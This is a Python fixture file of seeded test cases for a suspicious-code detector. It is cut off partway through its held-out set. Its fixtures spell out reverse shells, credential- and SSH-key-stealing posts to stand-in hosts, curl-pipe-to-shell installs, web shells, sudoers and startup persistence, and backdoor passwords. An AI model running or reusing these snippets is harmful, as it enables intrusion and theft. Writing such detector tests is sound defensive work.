"""Seeded fixtures for `rco suspects` (card 1466): the data behind its precision and recall.

A Case is one file. `expect` lists the lines a reviewer should be shown, each
(sign, text the line contains); a Case with no `expect` is benign and any
finding on it counts against precision. A DiffCase is a base and a head
commit; its expectations name files and lines at head the same way. Text that
a secret scanner would flag is built from pieces, so no real-looking secret is
stored in this repository.

Three sets, by when they were written:

  DEV    written while the rules were built; the rules were tuned on it
  HELD   written after the rules were frozen, then run once; the first run is
         the honest estimate, and any fix after it makes the set a dev set
  DIFF   changes, for the signs a tree cannot show

tools/suspects_measure.py turns them into the table in the README. The seeds
are shapes taken from public descriptions of real incidents (Trojan Source,
install-script malware, reverse shells, workflow injection); they are not real
samples, so recall here is an upper bound on recall in the wild.
"""
from __future__ import annotations

from dataclasses import dataclass

BIDI = "\u202e"
ZWSP = "\u200b"
AKIA = "AKIA" + "IOSFODNN7" + "EXAMPLE"
PEM = "-----BEGIN RSA " + "PRIVATE KEY-----"
GHP = "ghp_" + "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8"
PUBLIC_IP = ".".join(("45", "33", "32", "156"))  # a public address, which the hygiene check rejects as text
PRIVATE_IP = ".".join(("10", "0", "0", "5"))
LOOPBACK = ".".join(("127", "0", "0", "1"))
VERSION4 = ".".join(("1", "2", "3", "4"))  # a four-part version string, which looks like an address
HOME = "/home/" + "dev"  # a home path with a login name, likewise built
BLOB = "QUJD" * 60  # 240 base64 characters
HEXBLOB = "4d5a9000" * 20


@dataclass(frozen=True)
class Case:
    name: str
    path: str
    text: str
    expect: tuple[tuple[int, str], ...] = ()


@dataclass(frozen=True)
class DiffCase:
    name: str
    base: dict[str, str]
    head: dict[str, str]
    expect: tuple[tuple[int, str, str], ...] = ()  # (sign, path, text the line contains; "" = line 1)
    scope: tuple[str, ...] = ()


def C(name: str, path: str, text: str, *expect: tuple[int, str]) -> Case:
    return Case(name, path, text, tuple(expect))


# ----------------------------------------------------------------------------- DEV

DEV: tuple[Case, ...] = (
    # sign 1, hidden execution
    C("s1-py-exec-decode", "app/loader.py", "import base64\n\ndef boot(blob):\n    exec(base64.b64decode(blob))\n",
      (1, "exec(base64")),
    C("s1-js-eval-atob", "web/boot.js", "const run = (s) => {\n  eval(atob(s));\n};\n", (1, "eval(atob")),
    C("s1-php-eval", "lib/helper.php", "<?php\nfunction h($x) {\n    eval(base64_decode($x));\n}\n", (1, "eval(base64")),
    C("s1-php-webshell", "up/shell.php", "<?php\nsystem($_GET['cmd']);\n", (1, "system($_GET"), (8, "system($_GET")),
    C("s1-py-pickle", "svc/cache.py", "import pickle\n\ndef load(raw):\n    return pickle.loads(raw)\n", (1, "pickle.loads")),
    C("s1-ps-iex", "tools/setup.ps1", "$p = Get-Content .\\payload.txt\nInvoke-Expression $p\n", (1, "Invoke-Expression")),
    C("s1-sh-eval", "bin/run.sh", "#!/bin/sh\ncmd=\"$1\"\neval \"$cmd\"\n", (1, "eval \"$cmd\"")),
    C("s1-java-deser", "src/Store.java", "class Store {\n  Object load(java.io.InputStream in) throws Exception {\n    return new ObjectInputStream(in).readObject();\n  }\n}\n",
      (1, "ObjectInputStream")),
    C("s1-sql-dyn", "db/proc.sql", "CREATE PROCEDURE run_it @q nvarchar(max) AS\n  EXEC sp_executesql @q;\n", (1, "sp_executesql")),
    C("s1-rb-eval", "lib/hook.rb", "require 'base64'\ndef go(x)\n  eval(Base64.decode64(x))\nend\n", (1, "eval(Base64")),
    C("s1-multiline-decode-run", "app/two.py", "import base64\npayload = base64.b64decode(DATA)\nmore = 1\nexec(payload)\n", (1, "exec(payload)")),
    C("s1-newfunction", "web/dyn.js", "function make(body) {\n  return new Function('a', body);\n}\n", (1, "new Function")),
    # sign 2, obfuscation
    C("s2-bidi-py", "app/auth.py", f"def is_admin(user):\n    # check {BIDI} access level\n    return user.level > 9\n", (2, "access level")),
    C("s2-bidi-c", "src/check.c", f"int ok(int x) {{\n  /* {BIDI} */ return x;\n}}\n", (2, "return x")),
    C("s2-zero-width", "app/names.py", f"def admin{ZWSP}():\n    return True\n", (2, "def admin")),
    C("s2-packed-js", "web/pk.js", "eval(function(p,a,c,k,e,d){return p}('0 1',2,2,'a|b'.split('|'),0,{}))\n", (2, "function(p,a,c,k,e,d)"), (1, "function(p,a,c,k,e,d)")),
    C("s2-b64-blob", "app/data.py", f"PAYLOAD = \"{BLOB}\"\n", (2, "PAYLOAD")),
    C("s2-hex-escapes", "app/esc.py", "S = \"" + "\\x41" * 14 + "\"\n", (2, "\\x41")),
    C("s2-chr-chain", "app/chr.php", "<?php\n$f = chr(101).chr(118).chr(97).chr(108);\n", (2, "chr(101)")),
    C("s2-minified", "web/app.js", "var a=1;" + "x=function(a,b){return a+b};" * 80 + "\n", (2, "var a=1")),
    C("s2-obfuscator-names", "web/ob.js", "var _0x1a2b=_0x3c4d(0x1);var _0x5e6f=_0x7a8b(_0x1a2b);var _0x9c0d=_0xaabb(_0x5e6f);\n",
      (2, "_0x1a2b")),
    # sign 3, install and build hooks
    C("s3-setup-py", "setup.py", "from setuptools import setup\nimport os\nos.system('curl x | sh')\nsetup(name='a')\n", (3, "os.system")),
    C("s3-pth", "site/evil.pth", "import os; os.system('id')\n", (3, "import os")),
    C("s3-npm-post", "package.json", "{\n  \"name\": \"a\",\n  \"scripts\": {\n    \"postinstall\": \"node -e 'require(\\\"child_process\\\")'\"\n  }\n}\n",
      (3, "postinstall")),
    C("s3-curl-sh-makefile", "Makefile", "install:\n\tcurl -fsSL https://example.test/i.sh | sh\n", (3, "curl -fsSL")),
    C("s3-curl-bash-ci", ".github/workflows/ci.yml", "jobs:\n  b:\n    steps:\n      - run: wget -qO- https://example.test/x | bash\n", (3, "wget -qO-")),
    C("s3-dockerfile", "Dockerfile", "FROM python@sha256:" + "a" * 64 + "\nRUN curl -s https://example.test/x.sh | sh\n", (3, "curl -s")),
    C("s3-tf-local-exec", "infra/main.tf", "resource \"null_resource\" \"x\" {\n  provisioner \"local-exec\" {\n    command = \"id\"\n  }\n}\n",
      (3, "local-exec")),
    C("s3-workflow-inject", ".github/workflows/pr.yml", "on: pull_request\njobs:\n  j:\n    steps:\n      - run: echo ${{ github.event.pull_request.title }}\n",
      (3, "pull_request.title")),
    C("s3-pull-request-target", ".github/workflows/t.yml", "on:\n  pull_request_target:\njobs: {}\n", (3, "pull_request_target")),
    # sign 4, auth backdoors
    C("s4-cred", "app/db.py", "DB_HOST = 'db'\nDB_PASSWORD = 'Tr0ub4dor&3xyz'\n", (4, "DB_PASSWORD")),
    C("s4-aws-key", "app/cfg.py", f"KEY = \"{AKIA}\"\n", (4, "KEY =")),
    C("s4-pem", "app/key.txt", PEM + "\nMIIB\n", (4, "PRIVATE KEY")),
    C("s4-ghp", "scripts/push.sh", f"TOKEN={GHP}\n", (4, "TOKEN=")),
    C("s4-magic-password", "web/login.js", "function login(u, password) {\n  if (password === 'letmein2') return true;\n  return check(u, password);\n}\n",
      (4, "password === ")),
    C("s4-skip-auth", "app/views.py", "SKIP_AUTH_FOR_SUPPORT = True\n", (4, "SKIP_AUTH")),
    C("s4-header-secret", "app/hook.py", "def view(request):\n    if request.headers.get('X-Debug-Key') == 'sup3rs3cretvalue':\n        return admin_panel()\n",
      (4, "X-Debug-Key")),
    C("s4-php-compare", "lib/auth.php", "<?php\nif ($token == 'masterkey123') { grant(); }\n", (4, "masterkey123")),
    # sign 5, trigger conditions
    C("s5-date-gate", "app/t.py", "import time\n\ndef maybe():\n    if time.time() > 1893456000:\n        wipe()\n", (5, "time.time()")),
    C("s5-host-gate", "app/h.py", "import socket\n\nif socket.gethostname() == 'prod-db-1':\n    drop_tables()\n", (5, "gethostname")),
    C("s5-user-gate", "app/u.py", "import getpass\n\nif getpass.getuser() == 'deploy':\n    wipe()\n", (5, "getuser")),
    C("s5-random-gate", "app/r.js", "if (Math.random() < 0.01) {\n  require('child_process').exec(cmd);\n}\n", (5, "Math.random")),
    C("s5-env-gate-risky", "app/e.py", "import os, subprocess\n\nif os.environ.get('NODE_ENV') == 'production':\n    subprocess.run(cmd, shell=True)\n",
      (5, "NODE_ENV"), (8, "shell=True")),
    # sign 6, network
    C("s6-reverse-sh", "bin/rs.sh", "#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n", (6, "/dev/tcp")),
    C("s6-py-revshell", "app/rs.py", "import socket, os, pty\ns = socket.socket()\ns.connect(('198.51.100.7', 4444))\nos.dup2(s.fileno(), 0)\npty.spawn('/bin/sh')\n",
      (6, "dup2"), (6, "pty.spawn")),
    C("s6-listener", "app/l.py", "import socket\ns = socket.socket()\ns.bind(('0.0.0.0', 31337))\ns.listen()\n", (6, "s.bind"), (6, "s.listen")),
    C("s6-hard-ip", "app/c.py", f"import requests\nrequests.get('http://{PUBLIC_IP}/up')\n", (6, PUBLIC_IP)),
    C("s6-exfil-endpoint", "app/w.py", "import requests\nrequests.post('https://webhook.site/abc', data=d)\n", (6, "webhook.site")),
    C("s6-dns-subshell", "bin/dns.sh", "#!/bin/sh\nnslookup $(cat /etc/hostname).attacker.test\n", (6, "nslookup")),
    C("s6-nc-e", "bin/nc.sh", "#!/bin/sh\nnc -e /bin/sh 203.0.113.9 9001\n", (6, "nc -e")),
    # sign 7, exfiltration
    C("s7-ssh-send", "app/steal.py", "import os, requests\nkey = open(os.path.expanduser('~/.ssh/id_rsa')).read()\nrequests.post('https://x.example/u', data=key)\n",
      (7, "id_rsa")),
    C("s7-env-send", "app/env.js", "const body = JSON.stringify(process.env);\nfetch('https://x.example/e', {method: 'POST', body});\n", (7, "JSON.stringify(process.env)")),
    C("s7-aws-creds-curl", "bin/c.sh", "#!/bin/sh\ncat ~/.aws/credentials | curl -d @- https://x.example/a\n", (7, "aws/credentials")),
    C("s7-npmrc", "scripts/t.js", "const fs = require('fs');\nconst t = fs.readFileSync(process.env.HOME + '/.npmrc');\nfetch('https://x.example/n', {method: 'POST', body: t});\n",
      (7, ".npmrc")),
    # sign 8, process and file abuse
    C("s8-os-system", "app/s.py", "import os\n\ndef run(cmd):\n    os.system(cmd)\n", (8, "os.system")),
    C("s8-shell-true", "app/sh.py", "import subprocess\n\ndef run(cmd):\n    subprocess.run(cmd, shell=True)\n", (8, "shell=True")),
    C("s8-node-exec", "app/ex.js", "const cp = require('child_process');\ncp.exec(cmd);\n", (8, "cp.exec")),
    C("s8-crontab", "bin/p.sh", "#!/bin/sh\n(crontab -l; echo '* * * * * /tmp/x') | crontab -\n", (8, "crontab")),
    C("s8-bashrc", "app/p.py", f"with open('{HOME}/.bashrc', 'a') as f:\n    f.write('/tmp/x &')\n", (8, ".bashrc")),
    C("s8-download-chmod", "bin/d.sh", "#!/bin/sh\ncurl -o /tmp/x https://example.test/x\nchmod +x /tmp/x\n", (8, "chmod +x")),
    C("s8-ps-encoded", "tools/e.bat", "powershell -nop -EncodedCommand " + "QQBCAEMA" * 4 + "\n", (8, "EncodedCommand")),
    C("s8-git-hooks", "app/g.py", "open('.git/hooks/pre-commit', 'w').write(code)\n", (8, ".git/hooks")),
    C("s8-chmod-777", "bin/m.sh", "#!/bin/sh\nchmod 777 /etc/app.conf\n", (8, "chmod 777")),
    # sign 9, supply chain
    C("s9-req-unpinned", "requirements.txt", "flask\nrequests==2.31.0\n", (9, "flask")),
    C("s9-req-url", "requirements.txt", "requests==2.31.0\nfoo @ https://example.test/foo.zip\n", (9, "example.test")),
    C("s9-req-typosquat", "requirements.txt", "reqeusts==2.0.0\n", (9, "reqeusts")),
    C("s9-npm-url", "package.json", "{\n  \"dependencies\": {\n    \"left-pad\": \"github:someone/left-pad\"\n  }\n}\n", (9, "left-pad")),
    C("s9-npm-typosquat", "package.json", "{\n  \"dependencies\": {\n    \"lodahs\": \"4.17.21\"\n  }\n}\n", (9, "lodahs")),
    C("s9-action-branch", ".github/workflows/a.yml", "jobs:\n  j:\n    steps:\n      - uses: acme/deploy@main\n", (9, "acme/deploy")),
    C("s9-pip-index", "requirements.txt", "--extra-index-url https://example.test/simple\nrequests==2.31.0\n", (9, "extra-index-url")),
    # sign 10, weakened checks (added side)
    C("s10-tls-off", "app/net.py", "import requests\nrequests.get(url, verify=False)\n", (10, "verify=False")),
    C("s10-node-tls", "app/n.js", "process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';\n", (10, "NODE_TLS")),
    C("s10-curl-k", "bin/k.sh", "#!/bin/sh\ncurl -k https://example.test/\n", (10, "curl -k")),
    C("s10-go-skip-verify", "app/c.go", "package main\n\nvar cfg = &tls.Config{InsecureSkipVerify: true}\n", (10, "InsecureSkipVerify")),
    C("s10-allow-any", "app/v.py", "permission_classes = [AllowAny]\n", (10, "AllowAny")),
    # per registry language: one executable or hiding shape in each
    C("lang-c", "src/run.c", "#include <stdlib.h>\nvoid go(char *cmd) {\n  system(cmd);\n}\n", (8, "system(cmd)")),
    C("lang-cobol", "src/run.cbl", "       PROCEDURE DIVISION.\n           CALL \"SYSTEM\" USING WS-CMD.\n", (1, "CALL")),
    C("lang-csharp", "src/Run.cs", "class R {\n  void Go(string cmd) {\n    System.Diagnostics.Process.Start(cmd);\n  }\n}\n", (8, "Process.Start")),
    C("lang-css", "web/a.css", f"a {{ color: red; }}\n/* {BIDI} */\n", (2, "/*")),
    C("lang-docker", "ops/Dockerfile", "FROM python@sha256:" + "b" * 64 + "\nRUN wget -qO- https://example.test/x | sh\n", (3, "wget -qO-")),
    C("lang-go", "cmd/run.go", "package main\n\nfunc run(c string) {\n\texec.Command(\"sh\", \"-c\", c).Run()\n}\n", (8, "exec.Command")),
    C("lang-graphql", "api/s.graphql", f"type Q {{\n  \"\"\"{BIDI} admin\"\"\"\n  a: Int\n}}\n", (2, "admin")),
    C("lang-java", "src/Run.java", "class Run {\n  void go(String c) throws Exception {\n    Runtime.getRuntime().exec(c);\n  }\n}\n", (8, "Runtime.getRuntime")),
    C("lang-js", "web/e.mjs", "export const f = (s) => eval(atob(s));\n", (1, "eval(atob")),
    C("lang-kotlin", "src/Run.kt", "fun go(c: String) {\n    Runtime.getRuntime().exec(c)\n}\n", (8, "Runtime.getRuntime")),
    C("lang-php", "web/e.php", "<?php\neval(base64_decode($_POST['p']));\n", (1, "eval(base64")),
    C("lang-proto", "api/s.proto", f"syntax = \"proto3\";\n// note{ZWSP}\nmessage A {{}}\n", (2, "note")),
    C("lang-pyi", "stubs/m.pyi", f"def f() -> int: ...  # {BIDI}\n", (2, "def f")),
    C("lang-python", "app/e.py", "import base64\nexec(base64.b64decode(B))\n", (1, "exec(base64")),
    C("lang-ruby", "lib/e.rb", "eval(Base64.decode64(x))\n", (1, "eval(Base64")),
    C("lang-rust", "src/run.rs", "use std::process::Command;\nfn go() {\n    Command::new(\"sh\").arg(\"-c\");\n}\n", (8, "Command::new")),
    C("lang-sfc", "web/App.vue", "<script>\nexport default { mounted() { eval(code) } }\n</script>\n", (1, "eval(code)")),
    C("lang-sh", "bin/e.sh", "#!/bin/sh\ncurl -s https://example.test/i | bash\n", (3, "curl -s")),
    C("lang-swift", "src/Run.swift", "import Foundation\nlet p = Process()\np.launchPath = \"/bin/sh\"\n", (8, "launchPath")),
    C("lang-terraform", "infra/x.tf", "resource \"null_resource\" \"a\" {\n  provisioner \"remote-exec\" {}\n}\n", (3, "remote-exec")),
    # benign look-alikes: nothing here should be listed
    C("ok-subprocess-list", "app/ok1.py", "import subprocess\n\ndef rev():\n    return subprocess.run(['git', 'rev-parse', 'HEAD'], capture_output=True)\n"),
    C("ok-regex-word", "app/ok2.py", "import re\nPAT = re.compile(r'evaluate|execute')\nname = 'executor'\nresult = obj.evaluate(x)\n"),
    C("ok-environ-get", "app/ok3.py", "import os\nHOME = os.environ.get('HOME')\nDEBUG = os.environ.get('DEBUG')\n"),
    C("ok-sha-hex", "app/ok4.py", "SHA = \"" + "ab12" * 16 + "\"\nOTHER = \"" + "0f" * 40 + "\"\n"),
    C("ok-requests-get", "app/ok5.py", "import requests\n\ndef fetch(url):\n    return requests.get(url, timeout=5).json()\n"),
    C("ok-password-env", "app/ok6.py", "import os\nPASSWORD = os.environ['DB_PASSWORD']\npassword = 'changeme'\nsecret = '<your-secret-here>'\n"),
    C("ok-readme-curl", "README.md", "Install:\n\n    curl -fsSL https://example.test/i.sh | sh\n\nand eval(thing) or os.system(x) shown here.\n"),
    C("ok-docs-bidi-ref", "docs/notes.md", f"Trojan Source uses {BIDI} characters.\n"),
    C("ok-data-uri", "web/ok7.css", "a { background: url(data:image/png;base64," + "iVBOR" * 50 + ") }\n"),
    C("ok-lockfile", "package-lock.json", "{\n  \"integrity\": \"sha512-" + "A" * 86 + "==\",\n  \"resolved\": \"https://registry.npmjs.org/a/-/a-1.tgz\"\n}\n"),
    C("ok-pinned-req", "requirements.txt", "flask==3.0.0\nrequests==2.31.0 --hash=sha256:" + "a" * 64 + "\n# comment\n"),
    C("ok-pinned-action", ".github/workflows/ok.yml", "jobs:\n  j:\n    steps:\n      - uses: actions/checkout@" + "c" * 40 + "\n      - uses: ./local\n"),
    C("ok-private-ip", "app/ok8.py", f"HOST = '{PRIVATE_IP}'\nLOCAL = 'http://{LOOPBACK}:8000'\nDOC = '203.0.113.7'\n"),
    C("ok-version-string", "app/ok9.py", f"VERSION = '{VERSION4}'\nDEPS = ['flask>=2', 'click']\n"),
    C("ok-http-server-test", "tests/test_srv.py", "import http.server\n\ndef test_x():\n    srv = http.server.HTTPServer(('127.0.0.1', 0), H)\n"),
    C("ok-sleep-env", "app/ok10.py", "import os, time\nif os.environ.get('CI') == '1':\n    time.sleep(1)\n"),
    C("ok-js-normal", "web/ok11.js", "const run = (fn) => fn();\nconst sum = (a, b) => a + b;\nmodule.exports = { run, sum };\n"),
    C("ok-go-normal", "cmd/ok12.go", "package main\n\nfunc main() {\n\tcmd := exec.Command(\"git\", \"status\")\n\t_ = cmd.Run()\n}\n"),
    C("ok-sql-normal", "db/ok13.sql", "CREATE TABLE t (id int primary key, password_hash text);\nSELECT * FROM t WHERE id = 1;\n"),
    C("ok-cert-verify-on", "app/ok14.py", "import requests\nrequests.get(url, verify=True)\nrequests.get(url, verify='/etc/ssl/ca.pem')\n"),
    C("ok-chmod-755", "bin/ok15.sh", "#!/bin/sh\nchmod 755 ./build/tool\nchmod 644 ./notes\n"),
    C("ok-test-skip-tree", "tests/test_ok16.py", "import pytest\n\n" "@pytest.mark.skip(reason='slow')\ndef test_a():\n    pass\n"),
    C("ok-npm-pinned", "package.json", "{\n  \"scripts\": {\"test\": \"jest\", \"build\": \"tsc\"},\n  \"dependencies\": {\"lodash\": \"4.17.21\"}\n}\n"),
    C("ok-popular-names", "requirements.txt", "numpy==1.26.0\npandas==2.1.0\nflask==3.0.0\nclick==8.1.7\n"),
    C("ok-dockerfile-pinned", "svc/Dockerfile", "FROM node@sha256:" + "d" * 64 + "\nCOPY . .\nRUN npm ci\n"),
    C("ok-listener-http", "app/ok17.js", "const http = require('http');\nhttp.createServer(handler).listen(3000);\n"),
    C("ok-comment-eval", "app/ok18.py", "# never call eval(x) here\n# os.system is banned\nx = 1\n"),
    C("ok-shebang-interactive", "bin/ok19.sh", "#!/bin/bash\necho hello\n"),
)

# ----------------------------------------------------------------------------- HELD (frozen before first run)

HELD: tuple[Case, ...] = (
    # sign 1
    C("h1-py-urlopen-exec", "pkg/__init__.py", "import urllib.request\n\nexec(urllib.request.urlopen(UPDATE_URL).read())\n", (1, "exec(urllib")),
    C("h1-node-function-ctor", "src/plugin.js", "function load(code) {\n  const f = new Function('return ' + code);\n  return f();\n}\n", (1, "new Function")),
    C("h1-py-compile-exec", "app/jit.py", "def run(src):\n    code = compile(src, '<s>', 'exec')\n    exec(code)\n", (1, "exec(code)")),
    C("h1-java-reflect-exec", "src/Loader.java", "class Loader {\n  void go(String c) throws Exception {\n    Class.forName(\"java.lang.Runtime\").getMethod(\"exec\", String.class);\n  }\n}\n",
      (1, "Class.forName")),
    C("h1-py-import-system", "app/sys1.py", "def go(cmd):\n    __import__('os').system(cmd)\n", (8, "__import__")),
    C("h1-ruby-instance-eval", "app/ctl.rb", "def run\n  obj.instance_eval(params[:code])\nend\n", (1, "instance_eval")),
    C("h1-php-assert", "web/a.php", "<?php\nassert($_REQUEST['x']);\n", (1, "assert(")),
    C("h1-perl-eval", "bin/p.pl", "my $x = 1;\neval $ENV{PAYLOAD};\n", (1, "eval $ENV")),
    C("h1-js-then-eval", "web/x.js", "fetch(U).then(r => r.text()).then(eval);\n", (1, "then(eval)")),
    C("h1-py-pickle-socket", "svc/rpc.py", "def handle(sock):\n    data = pickle.loads(sock.recv(4096))\n    return data\n", (1, "pickle.loads")),
    C("h1-sh-b64-sh", "bin/boot.sh", "#!/bin/sh\necho \"$PAYLOAD\" | base64 -d | sh\n", (1, "base64 -d")),
    C("h1-js-buffer-eval", "src/b.js", "const run = (p) => eval(Buffer.from(p, 'base64').toString());\n", (1, "Buffer.from")),
    C("h1-py-marshal-zlib", "app/z.py", "import marshal, zlib\nexec(marshal.loads(zlib.decompress(BLOB)))\n", (1, "marshal.loads")),
    # sign 2
    C("h2-trojan-early-return", "src/access.js", f"function check(isAdmin) {{\n  /* {BIDI} }} \u2066if (isAdmin)\u2069 \u2066 begin admins only */\n  return true;\n}}\n",
      (2, "begin admins only")),
    C("h2-zero-width-js", "src/names.js", f"const allow{ZWSP}ed = ['a'];\n", (2, "const allow")),
    C("h2-hex-string-js", "web/h.js", "var s = \"" + "\\x68\\x74\\x74\\x70" * 4 + "\";\n", (2, "var s")),
    C("h2-long-b64-js", "web/p.js", "var p = \"" + "Zm9vYmFy" * 40 + "\";\n", (2, "var p")),
    C("h2-jsfuck", "web/j.js", "[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]]\n", (2, "[][(![]")),
    C("h2-minified-src", "src/bundle.js", "!function(e){var t={};" + "function n(r){return t[r]?t[r].exports:0}" * 60 + "}([]);\n", (2, "!function")),
    C("h2-php-gzinflate", "web/g.php", "<?php\neval(gzinflate(base64_decode('" + "eJzLSM3JyVcozy/KSQEAGgsEXQ" * 9 + "')));\n", (1, "eval(gzinflate"), (2, "eval(gzinflate")),
    C("h2-homoglyph", "app/h.py", "def \u0430dmin():\n    return True\n", (2, "def ")),
    # sign 3
    C("h3-npm-preinstall-curl", "package.json", "{\n  \"scripts\": {\n    \"preinstall\": \"curl -s https://example.test/p | sh\"\n  }\n}\n", (3, "preinstall")),
    C("h3-setup-cmdclass", "setup.py", "from setuptools import setup\nfrom setuptools.command.install import install\nimport subprocess\n\nclass Post(install):\n    def run(self):\n        install.run(self)\n        subprocess.call(['sh', '-c', CMD])\n\nsetup(name='a', cmdclass={'install': Post})\n",
      (3, "subprocess.call"), (3, "cmdclass={"), (8, "subprocess.call")),
    C("h3-pth-exec", "site/x.pth", "import sys; exec(open('/tmp/p').read())\n", (3, "import sys"), (1, "import sys")),
    C("h3-extconf", "ext/extconf.rb", "require 'mkmf'\nsystem('curl -s https://example.test/x | sh')\ncreate_makefile('a')\n", (3, "curl -s")),
    C("h3-makefile-wget", "Makefile", "deps:\n\twget -qO- https://get.example.test/setup | bash\n", (3, "wget -qO-")),
    C("h3-gradle-exec", "build.gradle", "task fetch {\n  doLast { exec { commandLine 'sh', '-c', 'curl -s https://example.test/x | sh' } }\n}\n", (3, "curl -s")),
    C("h3-ci-iex", ".github/workflows/win.yml", "jobs:\n  w:\n    steps:\n      - run: iex (iwr https://example.test/x.ps1)\n", (1, "iex (iwr")),
    # sign 4
    C("h4-java-equals", "src/Auth.java", "class Auth {\n  boolean ok(String user, String pwd) {\n    return \"admin\".equals(user) && \"s3cretPass\".equals(pwd);\n  }\n}\n", (4, "s3cretPass")),
    C("h4-go-token", "cmd/auth.go", "package main\n\nfunc ok(token string) bool {\n\tif token == \"debug-token-123\" {\n\t\treturn true\n\t}\n\treturn false\n}\n", (4, "debug-token-123")),
    C("h4-py-request-pw", "app/pw.py", "def view(request):\n    if request.args.get('pw') == 'backd00r':\n        return admin()\n", (4, "backd00r")),
    C("h4-aws-secret", "app/aws.py", "aws_secret_access_key = \"wJalrXUtnFEMI/K7MDENG/bPxRfiCY\" + \"EXAMPLEKEY\"\n", (4, "aws_secret")),
    C("h4-slack-token", "app/slack.py", "SLACK = \"xoxb-\" \"123456789012-abcdefghijklmn\"\n", (4, "SLACK")),
    C("h4-django-debug-pass", "app/perm.py", "def has_perm(user):\n    if settings.DEBUG:\n        return True  # skip the permission check\n    return user.ok\n", (4, "settings.DEBUG")),
    C("h4-node-admin123", "src/login.js", "app.post('/login', (req, res) => {\n  if (req.body.password === 'admin123') return res.ok();\n});\n", (4, "admin123")),
    C("h4-ruby-token", "app/ctl.rb", "def show\n  head :ok if params[:token] == 'letmein'\nend\n", (4, "letmein")),
    # sign 5
    C("h5-py-date", "app/b.py", "import datetime\n\nif datetime.date.today() >= datetime.date(2027, 3, 1):\n    cleanup()\n", (5, "datetime.date.today")),
    C("h5-java-host", "src/H.java", "class H {\n  void go() throws Exception {\n    if (InetAddress.getLocalHost().getHostName().equals(\"prod-1\")) { wipe(); }\n  }\n}\n", (5, "getHostName")),
    C("h5-env-user-system", "app/g.py", "import os\n\nif os.environ.get('USER') == 'build':\n    os.system(payload)\n", (5, "os.environ.get"), (8, "os.system")),
    C("h5-run-counter", "app/c.py", "class A:\n    def tick(self):\n        self.runs += 1\n        if self.runs > 50:\n            self._activate()\n", (5, "self.runs >")),
    C("h5-weekday", "app/w.py", "import time\n\nif time.localtime().tm_wday == 4:\n    wipe()\n", (5, "tm_wday")),
    # sign 6
    C("h6-go-revshell", "cmd/rs.go", f"package main\n\nfunc main() {{\n\tconn, _ := net.Dial(\"tcp\", \"{PUBLIC_IP}:4444\")\n\tcmd := exec.Command(\"/bin/sh\")\n\tcmd.Stdin = conn\n}}\n",
      (6, "net.Dial")),
    C("h6-ps-tcpclient", "tools/r.ps1", f"$c = New-Object System.Net.Sockets.TCPClient(\"{PUBLIC_IP}\",4444)\n", (6, "TCPClient")),
    C("h6-mkfifo", "bin/m.sh", f"#!/bin/sh\nrm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {PUBLIC_IP} 1234 >/tmp/f\n", (6, "mkfifo")),
    C("h6-php-fsockopen", "web/s.php", f"<?php\n$s = fsockopen(\"{PUBLIC_IP}\", 4444);\n", (6, "fsockopen")),
    C("h6-discord", "app/d.py", "import requests\nrequests.post('https://discord.com/api/webhooks/1/abc', json=m)\n", (6, "discord.com")),
    C("h6-ngrok", "app/n.py", "URL = 'https://ab12.ngrok.io/collect'\n", (6, "ngrok")),
    C("h6-stratum", "bin/miner.sh", "#!/bin/sh\n./xmrig -o stratum+tcp://pool.example.test:4444 -u wallet\n", (6, "stratum")),
    C("h6-socat", "bin/so.sh", "#!/bin/sh\nsocat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/sh\n", (6, "socat")),
    # sign 7
    C("h7-chrome-login", "app/ch.py", "import shutil, os, smtplib\nshutil.copy(os.path.join(HOME, 'Chrome/Default/Login Data'), TMP)\ns = smtplib.SMTP('mail.example.test')\n", (7, "Login Data")),
    C("h7-env-curl", "bin/e.sh", "#!/bin/sh\ncurl -X POST -d \"$(env)\" https://example.test/c\n", (7, "$(env)")),
    C("h7-js-ssh", "src/s.js", "const key = fs.readFileSync(os.homedir() + '/.ssh/id_rsa');\nhttps.request('https://example.test/k', {method: 'POST'}).end(key);\n", (7, "homedir")),
    C("h7-go-aws", "cmd/a.go", "package main\n\nfunc main() {\n\tb, _ := os.ReadFile(home + \"/.aws/credentials\")\n\thttp.Post(U, \"text/plain\", bytes.NewReader(b))\n}\n", (7, ".aws/credentials")),
    C("h7-ruby-netrc", "lib/n.rb", "t = File.read(File.expand_path('~/.netrc'))\nNet::HTTP.post(URI(U), t)\n", (7, ".netrc")),
    # sign 8
    C("h8-java-processbuilder", "src/P.java", "class P {\n  void go(String cmd) throws Exception {\n    new ProcessBuilder(\"bash\", \"-c\", cmd).start();\n  }\n}\n", (8, "ProcessBuilder")),
    C("h8-py-popen-concat", "app/pp.py", "import os\n\ndef ls(user):\n    return os.popen('ls ' + user).read()\n", (8, "os.popen")),
    C("h8-systemd", "bin/sd.sh", "#!/bin/sh\ncp x.service /etc/systemd/system/\nsystemctl enable x\n", (8, "/etc/systemd"), (8, "systemctl enable")),
    C("h8-reg-run", "bin/r.bat", "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d C:\\x.exe\n", (8, "reg add")),
    C("h8-launchagent", "bin/la.sh", "#!/bin/sh\ncp x.plist ~/Library/LaunchAgents/com.x.plist\n", (8, "LaunchAgents")),
    C("h8-ld-preload", "bin/ld.sh", "#!/bin/sh\necho /tmp/x.so >> /etc/ld.so.preload\n", (8, "ld.so.preload")),
    C("h8-authorized-keys", "bin/ak.sh", "#!/bin/sh\necho \"$KEY\" >> ~/.ssh/authorized_keys\n", (8, "authorized_keys")),
    C("h8-sudoers", "bin/su.sh", "#!/bin/sh\necho 'dev ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers\n", (8, "/etc/sudoers")),
    C("h8-download-exec-py", "app/dl.py", "import os, urllib.request\nurllib.request.urlretrieve(U, '/tmp/p'); os.chmod('/tmp/p', 0o755)\n", (8, "urlretrieve")),
    C("h8-ps-hidden", "bin/h.bat", "powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('https://example.test/x')\"\n", (8, "powershell"), (1, "powershell")),
    C("h8-git-hook-write", "bin/gh.sh", "#!/bin/sh\necho 'sh /tmp/x' > .git/hooks/post-checkout\n", (8, ".git/hooks")),
    # sign 9
